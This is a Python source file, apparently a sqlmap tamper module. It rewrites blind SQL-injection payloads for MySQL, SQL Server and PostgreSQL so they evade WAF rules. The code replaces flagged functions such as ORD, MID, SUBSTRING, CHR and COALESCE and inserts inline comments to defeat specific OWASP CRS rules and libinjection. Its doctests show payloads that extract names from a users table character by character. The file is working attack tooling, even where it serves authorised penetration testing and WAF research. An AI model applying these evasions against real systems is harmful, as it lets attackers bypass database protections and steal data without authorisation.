#!/usr/bin/env python

"""
Copyright (c) 2006-2026 sqlmap developers (https://sqlmap.org)
See the file 'LICENSE' for copying permission
"""

import re

from lib.core.common import Backend
from lib.core.common import splitFields
from lib.core.common import zeroDepthSearch
from lib.core.enums import DBMS
from lib.core.enums import PRIORITY

__priority__ = PRIORITY.NORMAL

def dependencies():
    pass

def _balancedEnd(payload, start):
    """Index of the ')' matching the '(' at payload[start] (or -1)."""
    depth = 0
    idx = start
    while idx < len(payload):
        if payload[idx] == '(':
            depth += 1
        elif payload[idx] == ')':
            depth -= 1
            if depth == 0:
                return idx
        idx += 1
    return -1

def _balancedStart(payload, end):
    """Index of the '(' matching the ')' at payload[end] (or -1)."""
    depth = 0
    idx = end
    while idx >= 0:
        if payload[idx] == ')':
            depth += 1
        elif payload[idx] == '(':
            depth -= 1
            if depth == 0:
                return idx
        idx -= 1
    return -1

def _pgUnicodeLiteral(ordinal):
    """PostgreSQL Unicode-escape string literal for a code point, or None when out of range."""
    if ordinal <= 0 or ordinal > 0x10FFFF:
        return None
    if ordinal <= 0xFFFF:
        return "U&'\\%04X'" % ordinal
    return "U&'\\+%06X'" % ordinal

def _isSurrogate(ordinal):
    return 0xD800 <= ordinal <= 0xDFFF

def _pgByteaLiteral(ordinal):
    """UTF-8 bytea form of a code point (ordinal zero maps to the empty byte string)."""
    if ordinal == 0:
        return "CONVERT_TO('', 'UTF8')"
    literal = _pgUnicodeLiteral(ordinal)
    return "CONVERT_TO(%s, 'UTF8')" % literal if literal else None

def _rewritePgCasts(payload):
    """expr::type -> CAST(expr AS type) (the '::' cast form is scored by CRS)."""
    retVal = payload
    pos = 0
    while True:
        match = re.search(r"::\s*(?:character\s+varying|double\s+precision|timestamp(?:\s+with(?:out)?\s+time\s+zone)?|time(?:\s+with(?:out)?\s+time\s+zone)?|[A-Za-z_][A-Za-z0-9_]*)(?:\s*\(\s*\d+(?:\s*,\s*\d+)?\s*\))?(?:\[\])?", retVal[pos:], re.I)
        if not match:
            break
        start, end = pos + match.start(), pos + match.end()
        typ = retVal[start:end].split("::", 1)[1].strip()
        cursor = start - 1
        while cursor >= 0 and retVal[cursor].isspace():
            cursor -= 1
        if cursor < 0:
            pos = end
            continue
        if retVal[cursor] == ')':
            openIdx = _balancedStart(retVal, cursor)
            if openIdx < 0:
                pos = end
                continue
            left = openIdx - 1
            while left >= 0 and (retVal[left].isalnum() or retVal[left] in "_."):
                left -= 1
            begin = left + 1 if left + 1 < openIdx else openIdx
        else:
            left = cursor
            while left >= 0 and (retVal[left].isalnum() or retVal[left] in "_."):
                left -= 1
            begin = left + 1
            if begin > cursor:
                pos = end
                continue
        operand = retVal[begin:start]
        replacement = "CAST(%s AS %s)" % (operand, typ)
        retVal = retVal[:begin] + replacement + retVal[end:]
        pos = begin + len(replacement)
    return retVal

def _rewritePgCoalesce(payload):
    """COALESCE(a,b,...) -> CASE/*x*/WHEN ... (COALESCE is scored by CRS; inline comment breaks CRS 942230 CASE-WHEN regex)."""
    retVal = payload
    pos = 0
    while True:
        match = re.search(r"(?i)\bCOALESCE\s*\(", retVal[pos:])
        if not match:
            break
        start = pos + match.start()
        openIdx = pos + match.end() - 1
        end = _balancedEnd(retVal, openIdx)
        if end < 0:
            break
        args = [_rewritePgCoalesce(_).strip() for _ in splitFields(retVal[openIdx + 1:end])]
        if len(args) < 2:
            pos = end + 1
            continue
        branches = ["WHEN %s IS NOT NULL THEN %s" % (arg, arg) for arg in args[:-1]]
        replacement = "(CASE/*x*/%s ELSE %s END)" % (" ".join(branches), args[-1])
        retVal = retVal[:start] + replacement + retVal[end + 1:]
        pos = start + len(replacement)
    return retVal

def _rewritePgLike(payload):
    """LIKE (<pattern>) -> LIKE CAST((<pattern>) AS TEXT) (avoids CRS 942230 ') LIKE (', keeps libinjection below threshold)."""
    retVal = payload
    pos = 0
    while True:
        match = re.search(r"(?i)\bLIKE\s*\(", retVal[pos:])
        if not match:
            break
        start = pos + match.start()
        openIdx = pos + match.end() - 1
        end = _balancedEnd(retVal, openIdx)
        if end < 0:
            break
        inner = retVal[openIdx + 1:end]
        replacement = "LIKE CAST((%s) AS TEXT)" % inner
        retVal = retVal[:start] + replacement + retVal[end + 1:]
        pos = start + len(replacement)
    return retVal

def _rewritePgCase(payload):
    """CASE WHEN ... THEN ... END -> CASE/*x*/WHEN ... (inline comment breaks CRS 942230's CASE-WHEN regex)."""
    return re.sub(r"(?i)\bCASE\b(?!\s*/\*)\s*", "CASE/*x*/", payload)

def _rewritePgInference(payload):
    """
    Rewrites PostgreSQL blind reads:
      ASCII(SUBSTRING((expr)::text FROM pos FOR 1)) <op> <n>
      -> CONVERT_TO(RIGHT(LEFT(CAST(expr AS TEXT), pos), CAST((pos <= LENGTH(CAST(expr AS TEXT))) AS INTEGER)), 'UTF8') <op> CONVERT_TO(U&'\\XXXX', 'UTF8')

    Compares UTF-8 bytea values (unsigned byte order equals Unicode code-point order for valid UTF-8,
    independent of collation), handles the empty-string past-the-end sentinel via ordinal 0, and
    supports scalar comparisons (>,<,=,>=,<=,!=) as well as Huffman IN (...) sets.
    """
    retVal = payload
    pos = 0
    while True:
        match = re.search(r"(?i)\bASCII\s*\(\s*SUBSTRING\s*\(", retVal[pos:])
        if not match:
            break
        subOpen = pos + match.end() - 1
        subEnd = _balancedEnd(retVal, subOpen)
        if subEnd < 0:
            break
        cursor = subEnd + 1
        while cursor < len(retVal) and retVal[cursor].isspace():
            cursor += 1
        if cursor >= len(retVal) or retVal[cursor] != ')':
            pos += match.end()
            continue
        asciiEnd = cursor
        content = retVal[subOpen + 1:subEnd]
        fromIdx = next(iter(zeroDepthSearch(content, " FROM ")), None)
        if fromIdx is None:
            pos += match.end()
            continue
        operand = content[:fromIdx].strip()
        tailMatch = re.match(r"(?is)^(\d+)\s+FOR\s+1$", content[fromIdx + 6:].strip())
        if not tailMatch:
            pos += match.end()
            continue
        index = tailMatch.group(1)
        after = retVal[asciiEnd + 1:]
        compMatch = re.match(r"(?is)^\s*(>=|<=|!=|<>|>|<|=)\s*(\d+)\b", after)
        inMatch = re.match(r"(?is)^\s+IN\s*\(\s*([\d,\s]+)\s*\)", after)
        guarded = "RIGHT(LEFT(%s, %s), CAST((%s <= LENGTH(%s)) AS INTEGER))" % (operand, index, index, operand)
        byteExpr = "CONVERT_TO(%s, 'UTF8')" % guarded
        if inMatch:
            ordinals = [int(_) for _ in re.findall(r"\d+", inMatch.group(1)) if not _isSurrogate(int(_))]
            literals = [_pgByteaLiteral(_) for _ in ordinals]
            if any(_ is None for _ in literals):
                pos += match.end()
                continue
            replacement = "%s IN (%s)" % (byteExpr, ", ".join(literals)) if literals else "%s<>%s" % (byteExpr, byteExpr)
            consumed = asciiEnd + 1 + inMatch.end()
        elif compMatch:
            operator, ordinal = compMatch.group(1), int(compMatch.group(2))
            operator = "<>" if operator == "!=" else operator
            if _isSurrogate(ordinal):       # no such characters (and e.g. U&'\D800' is rejected): use the nearest valid neighbour
                if operator in ("=", "<>"):
                    operator, ordinal = ">" if operator == "=" else "<=", 0x10FFFF
                else:
                    ordinal = 0xD7FF if operator in (">", "<=") else 0xE000
            literal = _pgByteaLiteral(ordinal)
            if literal is None:
                pos += match.end()
                continue
            replacement = "%s %s %s" % (byteExpr, operator, literal)
            consumed = asciiEnd + 1 + compMatch.end()
        else:
            pos += match.end()
            continue
        start = pos + match.start()
        retVal = retVal[:start] + replacement + retVal[consumed:]
        pos = start + len(replacement)
    return retVal

def _pgTamper(payload):
    # string literals (incl. U&'' / E'') and quoted identifiers are masked as opaque identifier-like
    # tokens, so that no rewrite below can touch their content (e.g. 'a::b' or 'CASE WHEN')
    literals = []

    def _mask(value):
        literals.append(value)
        return "sqlmapliteral%dx" % (len(literals) - 1)

    # Note: first quote can be the one closing the string in the original statement (e.g. 1' AND 'a'='a)
    prefix = (re.search(r"\A[^'\"]*['\"](?=[\s);|+])", payload) or re.search(r"\A", payload)).group(0)

    retVal = re.sub(r"(?i)(?:\bU&|\bE)?'(?:''|[^'])*'|\"(?:\"\"|[^\"])*\"", lambda match: _mask(match.group(0)), payload[len(prefix):])
    retVal = re.sub(r"(?i)\bCHR\s*\(\s*(\d+)\s*\)", lambda match: _mask(_pgUnicodeLiteral(int(match.group(1)))) if _pgUnicodeLiteral(int(match.group(1))) else match.group(0), retVal)
    retVal = _rewritePgCasts(retVal)
    retVal = _rewritePgCoalesce(retVal)
    retVal = _rewritePgCase(retVal)
    retVal = _rewritePgLike(retVal)
    retVal = _rewritePgInference(retVal)
    return prefix + re.sub(r"sqlmapliteral(\d+)x", lambda match: literals[int(match.group(1))], retVal)

def _mysqlOrdinal(operator, ordinal):
    """
    Value which in a byte-ordered comparison acts the same as ordinal does in a (numeric) comparison with ORD().
    Those differ for (multi-byte) ordinals that are not valid UTF-8 characters (e.g. ORD(0xC3A9)<0x43FFF, while
    0xC3A9>0x043FFF), hence a nearest leading byte is being used in such cases.
    """

    if operator != '=' and ordinal > 0xFF:
        for first, last, lead in ((0xC280, 0xDFBF, 0x80), (0xE0A080, 0xEFBFBF, 0xE0), (0xF0908080, 0xF48FBFBF, 0xF0)):
            if ordinal < first:
                return lead
            elif ordinal <= last:
                return ordinal
        return 0xF5

    return ordinal

def _unwrapIsnull(query):
    """Rewrites sqlmap's MySQL NULL wrapper 'IFNULL(<x>,<y>)' into '(IF(<x> IS NULL,<y>,<x>))'."""
    retVal = query

    while True:
        match = re.search(r"(?i)IFNULL\(", retVal)

        if not match:
            break

        end = _balancedEnd(retVal, match.end() - 1)
        if end < 0:
            break

        inner = retVal[match.end():end]
        separator, depth = -1, 0     # the argument separator is the comma at the top level

        for index, char in enumerate(inner):
            if char == '(':
                depth += 1
            elif char == ')':
                depth -= 1
            elif char == ',' and depth == 0:
                separator = index

        if separator < 1:
            break

        field, default = inner[:separator], inner[separator + 1:]
        retVal = "%s(IF(%s IS NULL,%s,%s))%s" % (retVal[:match.start()], field, default, field, retVal[end + 1:])

    return retVal

def _reshape(payload, opener, tail, build):
    """Replace every 'opener(<balanced query>)<tail>' with build(query, tail-match)."""
    retVal = payload
    pos = 0
    while True:
        match = re.search(opener, retVal[pos:])
        if not match:
            break
        start = pos + match.start()
        cursor = pos + match.end()                  # should sit on the '(' of the query argument
        if cursor >= len(retVal) or retVal[cursor] != '(':
            pos = pos + match.end()
            continue
        end = _balancedEnd(retVal, cursor)
        if end < 0:
            pos = pos + match.end()
            continue
        query = retVal[cursor:end + 1]              # '(<query>)'
        rest = re.match(tail, retVal[end + 1:])
        if not rest:
            pos = pos + match.end()
            continue
        replacement = build(query, rest)

        if replacement is None:                     # builder declined, leave this occurrence alone
            pos = pos + match.end()
            continue

        retVal = retVal[:start] + replacement + retVal[end + 1 + rest.end():]
        pos = start + len(replacement)
    return retVal

def tamper(payload, **kwargs):
    """
    Replaces blind single-character reads (e.g. ORD(MID())) with byte-ordered comparisons, avoiding
    the function names commonly flagged by WAFs

      * MySQL:      ORD(MID((<q>),<p>,1))><n>
                 -> RIGHT(LEFT((<q>),<p>),(<p><=LENGTH(CONVERT((<q>) USING ascii))))>BINARY 0x<nn>
      * SQL Server: UNICODE(SUBSTRING((<q>),<p>,1))><n>   (also ASCII(SUBSTRING(...)))
                 -> CAST(RIGHT(LEFT((<q>),<p>),CASE WHEN <p><=LEN((<q>)) THEN 1 ELSE 0 END) AS VARBINARY)>0x<nn>
      * PostgreSQL: ASCII(SUBSTRING((<q>)::text FROM <p> FOR 1))><n>
                 -> CONVERT_TO(RIGHT(LEFT(CAST(<q> AS TEXT),<p>),CAST((<p><=LENGTH(CAST(<q> AS TEXT))) AS INTEGER)),'UTF8')>CONVERT_TO(U&'\\XXXX','UTF8')

    Requirement:
        * MySQL, Microsoft SQL Server or PostgreSQL

    Notes:
        * Bypasses anomaly-scoring WAFs (e.g. OWASP CRS) that score the function names
          ORD/MID/ASCII/SUBSTRING/UNICODE/CHR/COALESCE (rule 942151) and the function-comparison shape
          (942190). LEFT/RIGHT are not in those blocklists, so the cumulative score collapses (often
          to 0) while the single-character, byte-ordered semantics of the bisection are preserved.
        * On MySQL the character count runs over an ASCII copy of the value (one character, one byte),
          because CHAR_LENGTH() is blacklisted by the very same rule, and the NULL wrapper IFNULL() is
          rewritten to IF(). Counting bytes of the original instead would run past the end of a
          multi-byte value, and a bare 'SELECT IF(' would be scored by rule 942170.
        * MySQL 'BINARY' / SQL Server '... AS VARBINARY' force a byte (case- and accent-sensitive)
          comparison, so extraction stays exact under a case-insensitive default collation. Both use a
          native hex literal (0x<nn>), so nothing needs string-escaping.
        * PostgreSQL: the read is rewritten to a UTF-8 bytea comparison (unsigned byte order equals
          Unicode code-point order for valid UTF-8, independent of database collation). PostgreSQL
          wrappers are rewritten too, since CRS also scores COALESCE, CHR and '::' casts:
          CHR(n) -> U&'\\XXXX', expr::type -> CAST(expr AS type), COALESCE(a,b) -> a CASE expression
          with an inline comment before WHEN (preserves aggregate context and breaks CRS 942230's
          CASE-WHEN regex; CASE itself is also given the inline comment), and LIKE (...) ->
          LIKE CAST((...) AS TEXT) (sheds rule 942230 ') LIKE ('). Ordinal 0 (past end-of-string) maps
          to an empty bytea.
        * The character count is guarded (1 inside the string, 0 past its end), so a position beyond the
          end yields RIGHT(...,0)='' which compares below every byte - the NULL terminator that stops
          extraction, exactly like the original. A constant 1 would keep returning the last character
          forever and never terminate.

    >>> tamper('1 AND ORD(MID((SELECT IFNULL(CAST(name AS NCHAR),0x20) FROM users ORDER BY id LIMIT 0,1),5,1))>71')
    '1 AND RIGHT(LEFT((SELECT (IF(CAST(name AS NCHAR) IS NULL,0x20,CAST(name AS NCHAR))) FROM users ORDER BY id LIMIT 0,1),5),(5<=LENGTH(CONVERT((SELECT (IF(CAST(name AS NCHAR) IS NULL,0x20,CAST(name AS NCHAR))) FROM users ORDER BY id LIMIT 0,1) USING ascii))))>BINARY 0x47'
    >>> tamper('1 AND ORD(MID((SELECT 1),1,1))>0')
    '1 AND RIGHT(LEFT((SELECT 1),1),(1<=LENGTH(CONVERT((SELECT 1) USING ascii))))>BINARY 0x00'
    >>> tamper('1 AND ORD(MID((SELECT 1),1,1)) IN (65,66,0)')
    "1 AND BINARY RIGHT(LEFT((SELECT 1),1),(1<=LENGTH(CONVERT((SELECT 1) USING ascii)))) IN (0x41,0x42,'')"
    >>> tamper('1 AND 5141=5141')
    '1 AND 5141=5141'
    >>> tamper('1 AND ORD(MID((SELECT 1),1,1))<65')
    '1 AND RIGHT(LEFT((SELECT 1),1),(1<=LENGTH(CONVERT((SELECT 1) USING ascii))))<BINARY 0x41'
    >>> tamper('1 AND UNICODE(SUBSTRING((SELECT TOP 1 name FROM users),3,1))>64')
    '1 AND CAST(RIGHT(LEFT((SELECT TOP 1 name FROM users),3),CASE WHEN 3<=LEN((SELECT TOP 1 name FROM users)) THEN 1 ELSE 0 END) AS VARBINARY)>0x40'
    """

    if not payload:
        return payload

    if Backend.getIdentifiedDbms() == DBMS.PGSQL:
        return _pgTamper(payload)

    def _mysql(query, rest):
        position, operator, value = rest.group(1), rest.group(2), _mysqlOrdinal(rest.group(2), int(rest.group(3)))
        query = _unwrapIsnull(query)
        return "RIGHT(LEFT(%s,%s),(%s<=LENGTH(CONVERT(%s USING ascii))))%sBINARY 0x%02x" % (query, position, position, query, operator, value)

    def _mysqlSet(query, rest):
        # set-membership form of the same read ('... IN (<ordinals>)', used by the Huffman retrieval).
        # ORD('') is 0, so a past-the-end position matches the ordinal 0, which is the empty string here
        position = rest.group(1)
        ordinals = [int(_) for _ in rest.group(2).split(',') if _.strip().isdigit()]

        if not ordinals or any(_ > 255 for _ in ordinals):      # a byte comparison cannot represent those
            return None

        query = _unwrapIsnull(query)
        members = ",".join("''" if _ == 0 else "0x%02x" % _ for _ in ordinals)
        return "BINARY RIGHT(LEFT(%s,%s),(%s<=LENGTH(CONVERT(%s USING ascii)))) IN (%s)" % (query, position, position, query, members)

    def _mssql(query, rest):
        position, operator, value = rest.group(1), rest.group(2), int(rest.group(3))
        # shed sqlmap's SQL Server retrieval wrapper 'ISNULL(CAST(<x> AS NVARCHAR(<n>)),CHAR(<m>))' -> '(<x>)':
        # CHAR()/CAST are themselves scored by ASCII/SUBSTRING-class WAFs (unlike MySQL's 0x20 hex), so for a
        # clean inner query the whole read goes function-free (NULLs then read as end-of-string)
        query = re.sub(r"(?i)ISNULL\(CAST\((.+?) AS NVARCHAR\(\d+\)\),\s*CHAR\(\d+\)\)", r"(\1)", query)
        return "CAST(RIGHT(LEFT(%s,%s),CASE WHEN %s<=LEN(%s) THEN 1 ELSE 0 END) AS VARBINARY)%s0x%02x" % (query, position, position, query, operator, value)

    comma_tail = r"\s*,\s*(\d+)\s*,\s*1\)\)\s*(>=|<=|>|<|=)\s*(\d+)"
    set_tail = r"\s*,\s*(\d+)\s*,\s*1\)\)\s+IN\s*\(([\d,\s]+)\)"

    # also on payloads that are not single-character reads. Gated on MySQL, because IFNULL() is used
    # by H2, HSQLDB, Cubrid and others too, and IF() is not a function there
    if Backend.getIdentifiedDbms() == DBMS.MYSQL and re.search(r"(?i)IFNULL\(", payload):
        payload = _unwrapIsnull(payload)

    retVal = payload
    identifiedDbms = Backend.getIdentifiedDbms()

    if identifiedDbms in (None, DBMS.MYSQL):
        retVal = _reshape(retVal, r"(?i)ORD\(MID\(", set_tail, _mysqlSet)
        retVal = _reshape(retVal, r"(?i)ORD\(MID\(", comma_tail, _mysql)

    if identifiedDbms in (None, DBMS.MSSQL, DBMS.SYBASE):
        retVal = _reshape(retVal, r"(?i)(?:UNICODE|ASCII)\(SUBSTRING\(", comma_tail, _mssql)

    return retVal
